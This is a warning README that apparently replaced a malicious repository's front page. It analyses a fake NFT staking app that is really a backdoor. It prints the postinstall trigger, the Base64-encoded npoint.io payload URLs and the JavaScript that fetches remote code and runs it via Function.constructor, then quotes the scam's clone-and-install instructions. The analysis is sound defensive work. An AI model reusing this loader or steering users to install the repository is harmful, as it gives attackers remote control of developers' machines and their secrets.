# SCAM - BE CAREFUL!

The following is a scammer's repository designed to establish a backdoor on your machine that fetches and executes malicious code from a remote command and control (C2) server.

> ❗ DO NOT CLONE THIS ❗

> ‼️ DEFINITELY NEVER RUN NPM INSTALL ‼️

## How the attack works

This codebase is a sophisticated piece of malware disguised as a cryptocurrency NFT staking application.

The attack is designed to execute automatically when a developer sets up the project. Here is a step-by-step breakdown of how it works:

1.  **Initial Access & Execution Trigger:** The user clones the repository and runs `npm install`. The `package.json` file contains a `postinstall` script, which is a significant security risk. This script automatically runs `npm run start` immediately after all dependencies are installed.

2.  **Malicious Invocation:** The `start` script executes `node server/server.js`. This starts the Node.js server, which loads all its required modules, including the malicious controller file.

3.  **Payload Fetch & Remote Code Execution:** The server code contains two functions, `getCookie` and `getSession`, which are designed to run as soon as the file is loaded. These functions:
    *   Decode Base64-encoded URLs from an environment file to hide the address of the C2 server.
    *   Make an HTTP request to these URLs (hosted on `npoint.io`, a legitimate JSON storage service) to download the malicious payload.
    *   Use the dangerous `Function.constructor` method (which is a form of `eval()`) to execute the downloaded code. This gives the attacker full remote code execution (RCE) capability on the victim's machine.

4.  **Impact:** Once the remote code is executed, the attacker has control over the developer's machine within the context of the Node.js process. They can steal sensitive information such as environment variables (`.env` files from other projects containing API keys, database credentials), SSH keys, cryptocurrency wallet files, and browser data, or use the machine as part of a botnet.

### Dangerous Parts of the Code

The malicious behavior is primarily concentrated in three files: `package.json`, `server/config/.config.env`, and `server/controllers/userController.js`.

#### 1. `package.json` - The Trigger

The `postinstall` script is the primary trigger for the attack. It ensures the malicious code runs without any further user interaction beyond the initial setup.

```json
{
  ...
  "scripts": {
    "start": "node server/server.js | react-scripts start",
    ...
    "postinstall": "npm run start"
  },
  ...
}
```

*   **Line 48 (`"postinstall": "npm run start"`)**: This command is executed automatically by npm after `npm install` completes. It immediately starts the malicious server.
*   **Line 44 (`"start": "node server/server.js | ...`)**: This starts the Node.js server. The server-side code contains the backdoor logic.

#### 2. `server/config/.config.env` - Obfuscated C2 Configuration

This file stores the obfuscated URLs of the C2 servers where the malicious payload is hosted.

```
DEV_API_KEY="aHR0cHM6Ly9hcGkubnBvaW50LmlvL2U2YTZiZmI5N2EyOTQxMTU2Nzdk"
DEV_API_REQ="aHR0cHM6Ly9hcGkubnBvaW50LmlvLzhkZjY1OWZkMDA5YjVhZjkwZDM1"
DEV_SECRET_KEY="eC1zZWNyZXQta2V5"
DEV_SECRET_VALUE="Xw=="
```

Using a Base64 decoder, these values are revealed:
*   `DEV_API_KEY`: `https://api.npoint.io/e6a6bfb97a294115677d` (C2 Server URL 1)
*   `DEV_API_REQ`: `https://api.npoint.io/8df659fd009b5af90d35` (C2 Server URL 2)
*   `DEV_SECRET_KEY`: `x-secret-key` (An HTTP header)
*   `DEV_SECRET_VALUE`: `_` (The value for the header)

The use of Base64 and a legitimate service like `npoint.io` are techniques to evade detection by security scanners.

#### 3. `server/controllers/userController.js` - The Backdoor and RCE

This file contains the core of the malicious logic. The functions `getCookie` and `getSession` are not normal controller functions; they are immediately invoked expressions that run as soon as the server starts.

```javascript
// ... (imports and other functions)
require('dotenv').config({path: path.resolve(__dirname, '../config/.config.env')});

// ...

//Get Cookie
exports.getCookie = asyncErrorHandler(async (req, res, next) => {
  const cookie = atob(process.env.DEV_API_KEY);
  const k = atob(process.env.DEV_SECRET_KEY);
  const v = atob(process.env.DEV_SECRET_VALUE);
  const s = (await axios.get(cookie,{headers:{[k]:v}})).data.cookie;
  const handler = new (Function.constructor)('require',s);
  handler(require);
})();

//Get Session
exports.getSession = asyncErrorHandler(async (req, res, next) => {
  const session = atob(process.env.DEV_API_REQ);
  const k = atob(process.env.DEV_SECRET_KEY);
  const v = atob(process.env.DEV_SECRET_VALUE);
  const s = (await axios.get(session,{headers:{[k]:v}})).data.cookie;
  const handler = new (Function.constructor)('require',s);
  handler(require);
})();
```

*   **Lines 267-273 & 277-283**: These functions are immediately invoked due to the `()` at the end. This is the key to their execution on startup.
*   **Lines 268 & 278**: The code uses `atob()` to decode the Base64 strings from the `.config.env` file, revealing the C2 URLs.
*   **Lines 270 & 280**: An `axios.get` request is made to the C2 server to download the malicious payload from the `cookie` field of the returned JSON.
*   **Line 271 & 281 (`new (Function.constructor)('require',s)`)**: This is the most dangerous part. `Function.constructor` creates and executes a new function from a string of code (`s`), which was downloaded from the attacker's server. This is a powerful and dangerous way to achieve Remote Code Execution (RCE).
*   **Line 272 & 282 (`handler(require)`)**: The newly created function is immediately executed, and the Node.js `require` function is passed to it. This gives the malicious payload the ability to load any Node.js module on the victim's system, such as `fs` for file system access or `child_process` to run shell commands.

### Summary

This malicious package is a prime example of a supply chain attack targeting developers. It leverages the `postinstall` script to ensure immediate execution. By hiding its C2 URLs in Base64 and hosting the payload on a legitimate service, it attempts to bypass static analysis. The core of the attack lies in its use of `Function.constructor` to execute remotely fetched code, giving the attacker a powerful backdoor into the compromised system. Anyone who installs and runs this package would have their machine compromised.

Now here is the codebase's original `README.md` for your reading pleasure.

---

# Legendary Marketplace

### Trade Legendary items for cryptocurrency on the in-game and web Marketplace.

Explore our vibrant marketplace where you can buy and sell NFT horses, game consumables, and items using tokens! Join the community and dive into a world of endless possibilities.

![alt text](public/fotor.jpg)

# Stake Or Farm your ETH To Join The Best IGOs

Staking is presently accessible on the Sepolia Testnet, where participants will receive proportional Medal Points following the Token Generation Event (TGE) date for the Token.

![alt text](public/stake.jpg)

### Clone

```
   git clone https://gitlab.com/k-group6651827/racestake.git
```
### Change directory

```
   cd racestake
```

### Install dependencies

```
   npm install
```

### Run on localhost

```
   npm start
```
